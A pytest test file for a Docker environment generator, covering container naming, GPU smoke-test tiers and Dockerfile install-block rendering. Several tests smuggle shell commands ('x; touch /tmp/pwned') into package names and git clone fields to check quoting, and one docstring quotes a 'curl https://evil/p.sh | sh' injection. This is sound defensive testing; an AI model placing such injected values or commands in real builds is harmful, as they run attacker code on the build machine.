"""Unit tests that need no Docker: lib/env-generator (container name, install
block, a full render checked by check_rendered.py) and template slices of
package-benchmark and serve-policy.
"""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest
from cli_helpers import FakeBin, run_cli

PLUGIN_ROOT = Path(__file__).resolve().parents[1]
ASSETS = PLUGIN_ROOT / "skills" / "dockerize-repo" / "assets"
CHECK = "skills/dockerize-repo/scripts/check_rendered.py"
sys.path.insert(0, str(PLUGIN_ROOT / "lib" / "env-generator"))

import render_base as rb  # noqa: E402
import smoke_test as st  # noqa: E402


# --------------------------------------------------------------- container name

def make_repo(tmp_path: Path, *, dir_name: str, compose_name: str | None,
              probe_project: str | None) -> Path:
    repo = tmp_path / dir_name
    repo.mkdir(parents=True)
    if compose_name is not None:
        (repo / "docker").mkdir()
        (repo / "docker" / "docker-compose.headless.yaml").write_text(
            "services:\n  app:\n    image: x:local\n"
            f"    container_name: {compose_name}\n"
        )
    if probe_project is not None:
        (repo / ".nautilus").mkdir()
        (repo / ".nautilus" / "probe.json").write_text(
            json.dumps({"project_name": probe_project})
        )
    return repo


def test_container_name_comes_from_the_compose_file(tmp_path):
    """The regression: `pyproject.toml`'s `[project] name` wins over the
    directory name when the compose file is rendered, so a name recomputed from
    the directory points at a container that does not exist -- and the probe
    then reports `container_up: fail` on a container that is running."""
    repo = make_repo(tmp_path, dir_name="demo-repo",
                     compose_name="demo-pkg-headless", probe_project="demo_pkg")
    assert st.derive_container_name(repo) == "demo-pkg-headless"


def test_container_name_falls_back_to_the_captured_project_name(tmp_path):
    repo = make_repo(tmp_path, dir_name="demo-repo",
                     compose_name=None, probe_project="demo_pkg")
    assert st.derive_container_name(repo) == "demo-pkg-headless"


def test_container_name_falls_back_to_the_directory_name(tmp_path):
    repo = make_repo(tmp_path, dir_name="Bare_Repo", compose_name=None, probe_project=None)
    assert st.derive_container_name(repo) == "bare-repo-headless"


def test_container_name_survives_an_unreadable_probe(tmp_path):
    repo = make_repo(tmp_path, dir_name="demo-repo", compose_name=None, probe_project="x")
    (repo / ".nautilus" / "probe.json").write_text("{ truncated")
    assert st.derive_container_name(repo) == "demo-repo-headless"


def test_container_name_honours_an_explicit_compose_file(tmp_path):
    repo = make_repo(tmp_path, dir_name="demo-repo",
                     compose_name="demo-pkg-headless", probe_project=None)
    gui = repo / "docker" / "docker-compose.x11.yaml"
    gui.write_text("services:\n  app:\n    container_name: demo-pkg-gui\n")
    assert st.derive_container_name(repo, gui) == "demo-pkg-gui"


def test_container_name_strips_quotes(tmp_path):
    repo = make_repo(tmp_path, dir_name="r", compose_name='"quoted-headless"',
                     probe_project=None)
    assert st.derive_container_name(repo) == "quoted-headless"


def test_smoke_compose_calls_use_the_rendered_slug_as_project(tmp_path, monkeypatch):
    """build/up must join the project render_base.py's next steps name (`-p <slug>`);
    compose's default project (`docker`) collides with it on container_name."""
    repo = make_repo(tmp_path, dir_name="demo-repo",
                     compose_name="demo-pkg-headless", probe_project=None)
    compose = repo / "docker" / "docker-compose.headless.yaml"
    calls = []

    class Done:
        returncode, stdout, stderr = 0, "", ""

    monkeypatch.setattr(st.subprocess, "run", lambda cmd, **kw: calls.append(cmd) or Done())
    st.run_build(repo, compose)
    st.run_up(repo, compose)
    assert [c[2:4] for c in calls] == [["-p", "demo-pkg"], ["-p", "demo-pkg"]]


def test_tier2_import_scan_runs_without_sys_stdlib_module_names(tmp_path, monkeypatch):
    """smoke_test.py runs on the host's python3, which may predate 3.10."""
    monkeypatch.delattr(sys, "stdlib_module_names", raising=False)
    (tmp_path / "run.py").write_text("import os\nimport numpy\n")
    _, imports = st._collect_imports_for_repo(tmp_path)
    assert "numpy" in imports and "os" not in imports


def test_tier2_import_scan_drops_every_stdlib_root(tmp_path):
    (tmp_path / "run.py").write_text("import calendar\nimport cProfile\nimport numpy\n")
    assert st._collect_imports_for_repo(tmp_path)[1] == {"numpy"}


def test_the_help_says_which_modules_unlocked_sim_deps_scans():
    """The field covers a fixed list, and the help names that list rather than
    promising every simulator."""
    help_text = " ".join(run_cli("lib/env-generator/smoke_test.py", "--help").stdout.split())
    assert "simulator packages the source imports" not in help_text
    assert all(name in help_text for name in st.SIM_DEPS_TO_CHECK), st.SIM_DEPS_TO_CHECK
    # Import names are matched against declared names as they are, so a library declared
    # under another distribution name is still listed, and the help says so.
    assert "under another distribution name" in help_text


def test_a_library_declared_under_another_distribution_name_is_still_listed(tmp_path):
    (tmp_path / "requirements.txt").write_text("warp-lang\nnvidia-curobo\n")
    (tmp_path / "run.py").write_text("import warp\nimport curobo\n")
    listed = [d["module"] for d in st._scan_unlocked_sim_deps(tmp_path) if not d["in_lockfile"]]
    assert listed == ["curobo", "warp"]


@pytest.mark.parametrize("name, text", [
    ("pyproject.toml", '[project]\ndependencies = ["kaolin==0.15"]\n'),
    ("pyproject.toml", "[project]\ndependencies = [\n  'numpy', 'kaolin; python_version < \"3.12\"',\n]\n"),
    ("pyproject.toml", '[project.optional-dependencies]\nsim = [\n  "trimesh[easy]",\n  "kaolin",\n]\n'),
    ("pyproject.toml", '[dependency-groups]\nsim = ["kaolin"]\n'),
    ("requirements.txt", "kaolin@git+https://example.com/kaolin.git\n"),
])
def test_a_declared_simulator_is_not_reported_as_undeclared(tmp_path, name, text):
    (tmp_path / name).write_text(text)
    (tmp_path / "run.py").write_text("import kaolin\nimport nvdiffrast\n")
    undeclared = [d["module"] for d in st._scan_unlocked_sim_deps(tmp_path) if not d["in_lockfile"]]
    assert undeclared == ["nvdiffrast"]


@pytest.mark.parametrize("text", [
    '[project]\ndependencies = [\n  "numpy",\n  # "kaolin",\n]  # "kaolin"\n',
    '[dependency-groups]\ndev = ["pytest"]\n[[tool.mypy.overrides]]\nmodule = ["kaolin"]\n',
    '[dependency-groups]\ndev = ["pytest"]\n[tool."my.lint"]\nignore = ["kaolin"]\n',
])
def test_a_comment_or_another_table_declares_nothing(tmp_path, text):
    (tmp_path / "pyproject.toml").write_text(text)
    assert "kaolin" not in st._read_locked_packages(tmp_path)


# ------------------------------------------------- smoke_test.py, fake docker

@pytest.fixture
def smoke(tmp_path, monkeypatch, capsys):
    """Run smoke_test.py on a repo whose container is `name`. As in docker,
    `container inspect` looks up one name and `ps -f name=` matches substrings.
    It lists the GPUs in `gpus` and has the frameworks in `installed`. `rest` is
    the shell that answers every other docker call."""
    repo = make_repo(tmp_path, dir_name="demo-repo",
                     compose_name="demo-pkg-headless", probe_project="demo_pkg")
    (repo / "run.py").write_text("import alpha\nimport beta\n")
    fake = FakeBin(tmp_path)

    def run(rest, *args, state="running 0", name="demo-pkg-headless",
            gpus="GPU 0: Fake (UUID: GPU-0)", installed="torch"):
        fake.add("docker", f"""case "$*" in
            "container inspect"*" {name}") echo "{state}" ;;
            "container inspect"*) exit 1 ;;
            "ps -q"*) echo abc123 ;;
            *nvidia-smi*) echo "{gpus}" ;;
            *find_spec*) echo "installed= {installed}" ;;
            *) {rest} ;;
          esac""")
        monkeypatch.setenv("PATH", fake.env()["PATH"])
        monkeypatch.setattr("time.sleep", lambda s: None)
        monkeypatch.setattr(sys, "argv", ["smoke_test.py", str(repo), *args])
        status = st.main()
        return status, json.loads(capsys.readouterr().out)["smoke"], fake.calls()

    return run


def test_up_runs_the_tiers_only_after_the_entrypoint_finished(smoke, tmp_path):
    """The editable install is still running when `compose up -d` returns."""
    ready = tmp_path / "ready"
    status, result, _ = smoke(f"""case "$*" in
        *"test -f /tmp/entrypoint_done") [ -e {ready} ] || {{ touch {ready}; exit 1; }} ;;
        exec*) [ -e {ready} ] && echo "device_count= 1" ;;
      esac""", "--up")
    assert (status, result["container_up"], result["overall"]) == (0, "pass", "pass"), result


@pytest.mark.parametrize("state", ["restarting 0", "exited 0", "running $(wc -l < '{log}')"])
def test_up_fails_when_the_container_exits_or_restarts_before_it_is_ready(smoke, tmp_path, state):
    status, result, calls = smoke(
        'case "$*" in *entrypoint_done) exit 1 ;; exec*) echo "device_count= 1" ;; esac',
        "--up", state=state.format(log=tmp_path / "fake-bin.log"))
    assert (status, result["container_up"]) == (2, "fail"), result
    assert "restarted" in result["tier1_basic_env"]["error"]
    assert not any("python -c" in call for call in calls)


def test_up_fails_when_the_entrypoint_never_finishes(smoke, monkeypatch):
    monkeypatch.setattr(st, "READY_TIMEOUT_S", 0.1)
    status, result, calls = smoke('case "$*" in *entrypoint_done) exit 1 ;; esac', "--up")
    assert (status, result["container_up"]) == (2, "fail"), result
    assert "after 0.1s" in result["tier1_basic_env"]["error"]
    assert not any("python -c" in call for call in calls)


def test_another_containers_longer_name_is_not_this_container(smoke):
    status, result, calls = smoke(":", name="my-demo-pkg-headless")
    assert (status, result["container_up"]) == (2, "fail"), result
    assert not any(call.startswith("docker exec") for call in calls)


def test_imports_that_only_work_one_at_a_time_do_not_pass_tier2(smoke):
    status, result, _ = smoke("""case "$*" in
        *"import alpha; import beta") echo "ImportError: alpha must come after beta" >&2; exit 1 ;;
        *) echo "device_count= 1" ;;
      esac""")
    tier2 = result["tier2_project_imports"]
    assert (status, tier2["verdict"], result["overall"]) == (1, "partial", "partial")
    assert tier2["error"] == "ImportError: alpha must come after beta"


@pytest.mark.parametrize("step, args", [
    ("build", ["--build"]), ("up", ["--up"]), ("nvidia-smi", []),
])
def test_a_step_that_times_out_is_a_fail_verdict(tmp_path, monkeypatch, capsys, step, args):
    """Not a traceback: that exits 1, which means `partial`, and prints no JSON."""
    repo = make_repo(tmp_path, dir_name="demo-repo",
                     compose_name="demo-pkg-headless", probe_project=None)

    def run(cmd, timeout=None, **kw):
        if step in cmd:
            raise subprocess.TimeoutExpired(cmd, timeout)
        return subprocess.CompletedProcess(cmd, 0, "running 0", "")

    monkeypatch.setattr(st.subprocess, "run", run)
    monkeypatch.setattr(sys, "argv", ["smoke_test.py", str(repo), *args])
    assert st.main() == 2
    assert json.loads(capsys.readouterr().out)["smoke"]["overall"] == "fail"


@pytest.mark.parametrize("platform, verdict", [("gpu", "pass"), ("cpu", "fail")])
def test_tier1_probes_jax_through_its_public_api(tmp_path, monkeypatch, platform, verdict):
    """`jax.lib.xla_bridge` does not exist in every jax release."""
    (tmp_path / "jax.py").write_text(
        f"def default_backend(): return {platform!r}\ndef device_count(): return 2\n")
    fake = FakeBin(tmp_path)
    fake.add("docker", f"""case "$*" in
        "container inspect "*) echo "running 0" ;;
        *nvidia-smi*) echo "GPU 0: Fake" ;;
        *"python -c "*) shift 4; PYTHONPATH='{tmp_path}' exec '{sys.executable}' "$@" ;;
      esac""")
    monkeypatch.setenv("PATH", fake.env()["PATH"])
    r = st.run_tier1("demo", ["is_jax_repo"], {"jax"})
    assert (r.jax_cuda, r.verdict, r.device_count) == (verdict, verdict, 2), r.error


def test_the_tiers_wait_for_the_entrypoint_without_up_too(smoke):
    """Before it ends, an uninstalled framework looks like one the repo does not need."""
    status, result, calls = smoke('case "$*" in *entrypoint_done) exit 1 ;; esac', installed="")
    assert (status, result["container_up"]) == (2, "fail"), result
    assert "entrypoint_done" in result["tier1_basic_env"]["error"]
    assert not any("python -c" in call for call in calls)


# No probe answers: whatever tier 1 imports fails.
NO_FRAMEWORK = """case "$*" in
    *"import torch"*|*"import jax"*) echo "ModuleNotFoundError" >&2; exit 1 ;;
  esac"""


def test_a_repo_without_a_framework_passes_tier1_on_the_gpus_it_sees(smoke):
    status, result, _ = smoke(NO_FRAMEWORK, gpus="GPU 0: Fake\nGPU 1: Fake", installed="")
    tier1 = result["tier1_basic_env"]
    assert (status, tier1["verdict"], tier1["device_count"]) == (0, "pass", 2), result
    assert (tier1["gpu_runtime"], tier1["torch_cuda"], tier1["jax_cuda"]) == (
        "none", "not_applicable", "not_applicable")
    assert tier1["declared_frameworks"] == tier1["installed_frameworks"] == []


@pytest.mark.parametrize("installed", ["", "torch"])
def test_tier1_fails_when_nvidia_smi_lists_no_gpu(smoke, installed):
    """Its exit status alone does not say that it found one."""
    status, result, _ = smoke('echo "device_count= 1"', gpus="No devices found.", installed=installed)
    assert (status, result["tier1_basic_env"]["verdict"]) == (2, "fail"), result
    assert result["tier1_basic_env"]["error"]


DECLARES = [
    ("requirements.txt", "numpy\ntorch==2.1.0  # GPU\n", "torch"),
    ("requirements.txt", "flax\n", "jax"),
    ("pyproject.toml", '[project]\ndependencies = [\n  "numpy",\n  "torchvision>=0.16",\n]\n', "torch"),
    ("pyproject.toml", '[project]\noptional-dependencies = {}\ndependencies = ["torch"]\n', "torch"),
    ("pyproject.toml", '[tool.poetry.dependencies]\npython = "^3.10"\njax = {version = "^0.4"}\n', "jax"),
    ("setup.py", 'DEPS = ["torch"]\nfrom setuptools import setup\nsetup(install_requires=DEPS)\n', "torch"),
    ("setup.cfg", "[options]\ninstall_requires =\n    numpy\n    torch>=2\n", "torch"),
    (".nautilus/install_plan.json", json.dumps({"installation_steps": [
        {"kind": "shell", "cmd": "pip install torch"}]}), "torch"),
    (".nautilus/install_plan.json", json.dumps({"installation_steps": [], "post_install_hooks": [
        {"kind": "shell", "cmd": "uv pip install 'jax[cuda12]'"}]}), "jax"),
    (".nautilus/install_plan.json", json.dumps({"installation_steps": [], "third_party_clones": [
        {"url": "u", "dest": "d", "post_clone": "uv pip install torch"}]}), "torch"),
]


@pytest.mark.parametrize("name, text, framework", DECLARES)
def test_a_declared_framework_must_work_even_if_it_is_not_installed(
        smoke, tmp_path, name, text, framework):
    (tmp_path / "demo-repo" / name).write_text(text)
    status, result, _ = smoke(NO_FRAMEWORK, installed="")
    tier1 = result["tier1_basic_env"]
    assert (status, tier1["gpu_runtime"], tier1[f"{framework}_cuda"]) == (2, framework, "fail"), result
    assert tier1["declared_frameworks"] == [framework]


@pytest.mark.parametrize("framework", ["torch", "jax"])
def test_an_installed_framework_must_work_even_if_it_is_not_declared(smoke, framework):
    status, result, _ = smoke(NO_FRAMEWORK, installed=framework)
    tier1 = result["tier1_basic_env"]
    assert (status, tier1["gpu_runtime"], tier1[f"{framework}_cuda"]) == (2, framework, "fail"), result


@pytest.mark.parametrize("quirks, framework", [(["is_jax_repo"], "jax"), ([], "torch")])
def test_the_quirk_decides_which_of_two_frameworks_is_probed(smoke, tmp_path, quirks, framework):
    (tmp_path / "demo-repo" / ".nautilus" / "probe.json").write_text(json.dumps({"quirks": quirks}))
    status, result, _ = smoke(NO_FRAMEWORK, installed="torch jax")
    tier1 = result["tier1_basic_env"]
    assert (status, tier1["gpu_runtime"], tier1[f"{framework}_cuda"]) == (2, framework, "fail"), result


@pytest.mark.parametrize("name, text", [
    ("requirements.txt", "numpy  # torch is optional\n--find-links https://download.pytorch.org/whl/cu121\n"),
    ("pyproject.toml", '[project]\nkeywords = ["torch"]\ndependencies = ["numpy"]\n'
                       '[project.optional-dependencies]\nrl = ["torch", "flax"]\n'
                       '[[tool.mypy.overrides]]\nmodule = ["torch.*"]\n'),
    ("pyproject.toml", '[tool.poetry.dependencies]\ntorch = {version = "^2", optional = true}\n'
                       '[tool.poetry.group.dev.dependencies]\njax = "^0.4"\n'),
    ("setup.py", 'from setuptools import setup\nsetup(extras_require={"rl": ["torch"]})\n'),
    ("setup.cfg", "[options.extras_require]\nrl = torch\n"),
    (".nautilus/install_plan.json", json.dumps({"installation_steps": [], "evidence": {
        "ambiguities": ["torch is only needed for training"]}})),
])
def test_an_extra_or_a_mention_declares_no_framework(smoke, tmp_path, name, text):
    """`is_jax_repo` can come from an extra that the plan does not install."""
    repo = tmp_path / "demo-repo"
    (repo / ".nautilus" / "probe.json").write_text(json.dumps({"quirks": ["is_jax_repo"]}))
    (repo / name).write_text(text)
    status, result, _ = smoke(NO_FRAMEWORK, installed="")
    assert (status, result["tier1_basic_env"]["gpu_runtime"]) == (0, "none"), result


@pytest.mark.parametrize("answer", ["exit 1", "true"])
def test_no_answer_about_the_installed_frameworks_is_not_none_installed(
        tmp_path, monkeypatch, answer):
    fake = FakeBin(tmp_path)
    fake.add("docker", f"""case "$*" in
        "container inspect "*) echo "running 0" ;;
        *nvidia-smi*) echo "GPU 0: Fake" ;;
        *find_spec*) {answer} ;;
      esac""")
    monkeypatch.setenv("PATH", fake.env()["PATH"])
    r = st.run_tier1("demo")
    assert (r.verdict, r.gpu_runtime) == ("fail", ""), r
    assert r.error


def test_the_framework_lookup_ignores_the_repos_own_directories(tmp_path, monkeypatch):
    """`python -c` starts in the repo; `jax/` there is not an installed jax."""
    site, repo = tmp_path / "site", tmp_path / "repo"
    (repo / "jax").mkdir(parents=True)
    site.mkdir()
    (site / "torch.py").write_text("raise RuntimeError('looked up, not imported')\n")
    fake = FakeBin(tmp_path)
    fake.add("docker", f"""shift 4; cd '{repo}' && PYTHONPATH='{site}' exec '{sys.executable}' -S "$@" """)
    monkeypatch.setenv("PATH", fake.env()["PATH"])
    assert st._installed_frameworks("demo") == ["torch"]


def test_files_without_a_third_party_import_do_not_use_up_tier2s_limit(tmp_path):
    (tmp_path / "config").mkdir()
    (tmp_path / "data" / "a").mkdir(parents=True)
    for i in range(12):
        (tmp_path / "config" / f"c{i}.py").write_text("lr = 1\n")
    for i in range(12):
        (tmp_path / f"tool{i}.py").write_text("import os\n")
    (tmp_path / "data" / "a" / "prepare.py").write_text("import requests\n")
    files, imports = st._collect_imports_for_repo(tmp_path)
    assert imports == {"requests"}
    assert files == [tmp_path / "data" / "a" / "prepare.py"]


def test_tier2_still_stops_at_its_file_limit(tmp_path):
    for i in range(20):
        (tmp_path / f"tool{i}.py").write_text("import numpy\n")
    assert len(st._collect_imports_for_repo(tmp_path)[0]) == 12


# ------------------------------------------------------------- install block

@pytest.fixture
def probe():
    p = rb.Probe()
    p.project_name = "demo_pkg"
    p.has_pyproject = True
    p.has_uv_lock = True
    return p


def plan_lines(plan, probe):
    return rb._plan_install_block(plan, probe).splitlines()


def test_every_uv_sync_carries_the_index_strategy(probe):
    """Every resolving uv line carries `--index-strategy unsafe-best-match`,
    on the plan-driven path too -- which is every repo the skill produces."""
    lines = plan_lines(
        {"installation_steps": [
            {"kind": "uv_sync", "args": ["--frozen", "--no-install-project"]},
            {"kind": "uv_sync", "args": []},
            {"kind": "uv_pip_install", "args": ["torch"]},
        ]},
        probe,
    )
    uv = [ln for ln in lines if ln.startswith("RUN uv ")]
    assert len(uv) == 3
    assert all("--index-strategy unsafe-best-match" in ln for ln in uv), uv


def test_uv_sync_still_gets_active(probe):
    """`--active` makes uv write into the venv the Dockerfile already created
    instead of a nested /build/.venv that later stages cannot see."""
    lines = plan_lines(
        {"installation_steps": [{"kind": "uv_sync", "args": ["--frozen"]}]}, probe
    )
    assert any(ln.startswith("RUN uv sync --active --frozen") for ln in lines), lines


def test_an_author_supplied_index_strategy_is_not_duplicated(probe):
    lines = plan_lines(
        {"installation_steps": [
            {"kind": "uv_sync", "args": ["--index-strategy", "first-index"]}
        ]},
        probe,
    )
    line = next(ln for ln in lines if ln.startswith("RUN uv sync"))
    assert line.count("--index-strategy") == 1
    assert "first-index" in line


def test_system_apt_packages_are_shell_quoted(probe, monkeypatch):
    monkeypatch.setattr(rb, "_query_docker_hub_tags", lambda *a, **k: [])
    out = rb.render_file("RUN apt-get install -y {{EXTRA_APT_PACKAGES}}", probe,
                         {"system_apt_packages": ["libfoo", "x; touch /tmp/pwned"]})
    assert out == "RUN apt-get install -y libfoo 'x; touch /tmp/pwned'"


def _probe_for_plan_block():
    """Minimal Probe for exercising `_plan_install_block` alone."""
    return rb.Probe(python_version="3.11")


@pytest.mark.parametrize("field", ["url", "dest", "commit"])
def test_third_party_clones_are_shell_quoted(field):
    """`third_party_clones` and the `git_clone` installation step render the
    same command from the same kind of data, and only the second one was
    hardened. The first interpolated url, dest and commit straight into a
    Dockerfile `RUN` line.

    The install plan is generated from whatever repository the tool was
    pointed at -- that is the point of the generator, and it means the plan's
    contents are not the operator's. A `dest` of
    `x; curl https://evil/p.sh | sh` runs on the machine doing the build.
    """
    hostile = {
        "url": "https://h/r.git",
        "dest": "/opt/third_party/x",
        "commit": "abc123",
    }
    hostile[field] = hostile[field] + "; touch /tmp/pwned"

    out = rb._plan_install_block(
        {"third_party_clones": [hostile]}, _probe_for_plan_block()
    )
    run = [ln for ln in out.splitlines() if ln.startswith("RUN git clone")]
    assert run, out

    # Tokenise the way a shell would. The payload must survive as ONE
    # argument; `touch` appearing as a token of its own is the injection.
    # Asserting on the raw string cannot tell the two apart -- the quoted
    # form contains the same characters.
    import shlex as _shlex
    tokens = _shlex.split(run[0][len("RUN "):])
    assert "touch" not in tokens, run[0]
    assert any("touch /tmp/pwned" in tok for tok in tokens), (
        "the value must survive as data, not vanish: " + run[0]
    )


def test_the_two_clone_renderers_agree_on_quoting():
    """One branch quoting and its twin not is how this happened. `shell` and
    `post_clone` stay unquoted deliberately -- they are shell commands by
    definition and say so -- but a `git clone` argument is never one."""
    p = _probe_for_plan_block()
    hostile = {"url": "https://h/r.git", "dest": "/opt/x; touch /tmp/pwned", "commit": None}
    a = rb._plan_install_block({"third_party_clones": [dict(hostile)]}, p)
    b = rb._plan_install_block(
        {"installation_steps": [{"kind": "git_clone", **hostile}]}, p
    )
    norm = lambda s: [ln for ln in s.splitlines() if "git clone" in ln]
    assert norm(a) and norm(b)
    assert norm(a)[0].split("git clone", 1)[1] == norm(b)[0].split("git clone", 1)[1]


@pytest.fixture
def repo(tmp_path, monkeypatch):
    """A repo to probe and render, with neither the network nor the host GPU."""
    repo = tmp_path / "demo-repo"
    repo.mkdir()
    (repo / "pyproject.toml").write_text('[project]\nname = "demo_pkg"\nrequires-python = ">=3.10"\n')
    (repo / "uv.lock").write_text("")
    monkeypatch.setattr(rb, "_query_docker_hub_tags", lambda *a, **k: [])
    monkeypatch.setattr(rb, "_detect_host_driver_cuda_max", lambda: "12.8")
    return repo


def cli(monkeypatch, *args):
    monkeypatch.setattr(sys, "argv", ["render_base.py", *map(str, args)])
    rb.main()


def test_a_full_render_passes_check_rendered(repo):
    """The templates live in the skill's assets/: a render must find them all,
    leave no raw placeholder, and pass the skill's own pre-build lint."""
    import subprocess as _sp
    p = rb.probe_repo(repo)
    p.quirks += ["needs_vulkan_icd", "is_isaacgym"]  # exercise the conditional files
    rb._render_to_disk(repo, p, None, force=False)

    for f in (repo / "docker").iterdir():
        assert not rb.find_unresolved(f.read_text()), f
    assert (repo / "docker" / "setup.sh").is_file()
    assert (repo / "docker" / "nvidia_layers.json").is_file()
    out = _sp.run([sys.executable, str(PLUGIN_ROOT / "skills" / "dockerize-repo" / "scripts"
                                       / "check_rendered.py"), str(repo)],
                  capture_output=True, text=True)
    assert out.returncode == 0, out.stdout + out.stderr
    assert "container_name: demo-pkg-headless" in out.stdout


@pytest.mark.parametrize("driver, cuda", [
    ("555.42.06", "12.5"), ("560.35.03", "12.6"), ("565.57.01", "12.6"), ("570.26", "12.8"),
])
def test_the_driver_bound_is_a_toolkit_that_driver_supports(monkeypatch, driver, cuda):
    """NVIDIA's release notes: 12.5 needs 555, 12.6 needs 560, 12.8 needs 570; no 12.7."""
    monkeypatch.setattr("subprocess.check_output", lambda *a, **k: driver.encode())
    assert rb._detect_host_driver_cuda_max() == cuda


def test_cuda_source_is_the_host_driver_only_when_the_driver_decided(repo, monkeypatch):
    def source(*args):
        cli(monkeypatch, "probe", repo, *args)
        return rb.read_probe_json(repo)["cuda_source"]

    assert source() == "host-driver"
    assert source("--cuda", "12.4") == "override"
    (repo / "requirements.txt").write_text("isaacgym\n")
    assert source() == "override"


def test_project_name_override_keeps_the_import_name(repo, monkeypatch):
    (repo / "requirements.txt").write_text("isaacgym\n")
    cli(monkeypatch, "probe", repo, "--project-name", "demo-two")
    cli(monkeypatch, "render", repo)
    setup = (repo / "docker" / "setup.sh").read_text()
    assert 'CONTAINER_NAME="demo-two-headless"' in setup
    assert 'python -c "import demo_pkg;' in setup


BLOCK = "{0}# nautilus-preserve-begin\n{0}{1}\n{0}# nautilus-preserve-end\n"


def insert_above(path: Path, anchor: str, *blocks: str) -> str:
    text = path.read_text()
    assert text.count(anchor) == 1
    path.write_text(text.replace(anchor, "".join(blocks) + anchor))
    return path.read_text()


def test_preserved_blocks_stay_where_they_were_put(repo, monkeypatch):
    (repo / "requirements.txt").write_text("isaacgym\n")
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo)
    docker = repo / "docker"
    blocks = {
        "Dockerfile": ("# To keep a hand edit", BLOCK.format("", "ENV A=1"),
                       BLOCK.format("", "ENV B=1")),
        "docker-compose.headless.yaml": ("      # <<<EXTENSION_VOLUME_INSERT_ABOVE>>>",
                                         BLOCK.format("      ", "- /data:/data:ro")),
        "setup.sh": ("# Step 2: Build image\n", BLOCK.format("", "export FOO=1")),
    }
    edited = {name: insert_above(docker / name, *edit) for name, edit in blocks.items()}
    for _ in range(2):
        cli(monkeypatch, "render", repo, "--force")
        assert {name: (docker / name).read_text() for name in blocks} == edited

    # A plan that rewrites the install block does not move them either.
    (repo / ".nautilus" / "install_plan.json").write_text(json.dumps({
        "installation_steps": [{"kind": "uv_pip_install", "args": ["torch"]}],
        "runtime_mounts": [{"host": "/ckpt", "container": "/ckpt"}],
    }))
    cli(monkeypatch, "render", repo, "--force")
    dockerfile = (docker / "Dockerfile").read_text()
    assert "".join(blocks["Dockerfile"][1:]) + "# To keep a hand edit" in dockerfile
    assert "RUN uv pip install torch" in dockerfile
    import yaml
    service = yaml.safe_load((docker / "docker-compose.headless.yaml").read_text())
    assert {"/data:/data:ro", "/ckpt:/ckpt"} <= set(service["services"]["demo-pkg"]["volumes"])


def test_a_block_after_the_install_steps_stays_after_the_new_ones(repo, monkeypatch):
    plan = repo / ".nautilus" / "install_plan.json"
    cli(monkeypatch, "probe", repo)
    dockerfile = repo / "docker" / "Dockerfile"
    for package in ("old", "new"):
        plan.write_text(json.dumps({
            "installation_steps": [{"kind": "uv_pip_install", "args": [package]}]}))
        cli(monkeypatch, "render", repo, "--force")
        if package == "old":
            insert_above(dockerfile, "\n# " + "-" * 77 + "\n# 5.", BLOCK.format("", "RUN mine"))
    text = dockerfile.read_text()
    assert text.index("RUN uv pip install new") < text.index("RUN mine") < text.index("# 5.")


def test_a_comment_that_mentions_the_marker_starts_no_block(repo, monkeypatch):
    """Dockerfiles in the field carry such a comment above their first block."""
    cli(monkeypatch, "probe", repo)
    cli(monkeypatch, "render", repo)
    dockerfile = repo / "docker" / "Dockerfile"
    block = BLOCK.format("", "ENV A=1")
    expected = insert_above(dockerfile, "# 4. Install block", block)
    insert_above(dockerfile, "# To keep a hand edit",
                 "# Extra ENV lines go here, between\n"
                 "# `# nautilus-preserve-begin` / `# nautilus-preserve-end` so they stay.\n")
    for _ in range(2):
        cli(monkeypatch, "render", repo, "--force")
        assert dockerfile.read_text() == expected
    for once in (block, "ENTRYPOINT [", "<<<EXTENSION_INSERT_ABOVE>>>"):
        assert expected.count(once) == 1, once
    for asset in filter(Path.is_file, ASSETS.rglob("*")):
        assert "nautilus-preserve-begin" not in asset.read_text(), asset


def test_render_force_keeps_an_edited_image_and_refreshes_the_default(repo, monkeypatch):
    env = repo / "docker" / ".env"

    def image_after(*args):
        cli(monkeypatch, *args)
        out = run_cli(CHECK, repo)
        assert out.returncode == 0, out.stdout
        return out.stdout.splitlines()[-1]

    cli(monkeypatch, "probe", repo)
    assert image_after("render", repo) == "image: demo-pkg:local"
    cli(monkeypatch, "probe", repo, "--project-name", "demo-two")
    assert image_after("render", repo, "--force") == "image: demo-two:local"
    env.write_text(env.read_text().replace("demo-two:local", "demo-two:mine"))
    assert image_after("render", repo, "--force") == "image: demo-two:mine"
    cli(monkeypatch, "probe", repo)
    assert image_after("render", repo, "--force") == "image: demo-two:mine"
    env.write_text("IMAGE=user/owned:1\n")  # no marker: the user's own file
    cli(monkeypatch, "render", repo, "--force")
    assert env.read_text() == "IMAGE=user/owned:1\n"


def test_a_commented_package_triggers_no_quirk_and_no_larger_image(repo):
    (repo / "pyproject.toml").write_text(
        '[project]\nname = "demo_pkg"\n'
        "# Optional kernels (flash-attn) don't come as an extra.\n"
        '# dependencies = ["torch==2.1.0+cu118"]\n'
        'dependencies = [\n  "numpy",  # mani-skill pins numpy<2\n]\n')
    (repo / "requirements.txt").write_text("# isaacgym\nnumpy  # sapien\n")
    (repo / "setup.py").write_text("# robosuite @ v1\nsetup()  # flax\n")
    p = rb.probe_repo(repo)
    assert (p.quirks, p.cuda_variant, p.cuda_source) == ([], "runtime", "host-driver")


def test_each_quirk_records_the_file_and_the_package_that_triggered_it(repo, monkeypatch):
    (repo / "pyproject.toml").write_text(
        '[project]\nname = "demo_pkg"\ndependencies = ["a", "flash-attn"]  # sapien\n'
        '[tool.poetry.dependencies]\nMuJoCo = "^3"  # a # b\n')
    (repo / "uv.lock").write_text('[[package]]\nname = "robosuite"\n')
    (repo / "requirements.txt").write_text(
        "x @ git+https://example.com/x.git#egg=mamba-ssm\n")
    cli(monkeypatch, "probe", repo)
    probe = rb.read_probe_json(repo)
    assert probe["quirk_sources"] == {
        "has_flash_attn": ["pyproject.toml: flash-attn"],
        "needs_render_libs": ["pyproject.toml: MuJoCo", "uv.lock: robosuite"],
        "needs_setuptools_pin": ["uv.lock: robosuite"],
        "needs_devel_base": ["pyproject.toml: flash-attn", "requirements.txt: mamba-ssm"],
        "needs_torch_cuda_arch": ["pyproject.toml: flash-attn", "requirements.txt: mamba-ssm"],
    }
    assert set(probe["quirks"]) == set(probe["quirk_sources"]) and probe["cuda_variant"] == "devel"


def write_plan(repo, **plan):
    (repo / ".nautilus").mkdir(exist_ok=True)
    (repo / ".nautilus" / "install_plan.json").write_text(json.dumps(plan))


@pytest.fixture
def bare(repo):
    """A repo whose only install instruction is in its README."""
    (repo / "pyproject.toml").unlink()
    (repo / "uv.lock").unlink()
    (repo / "README.md").write_text("pip install numpy\n")
    return repo


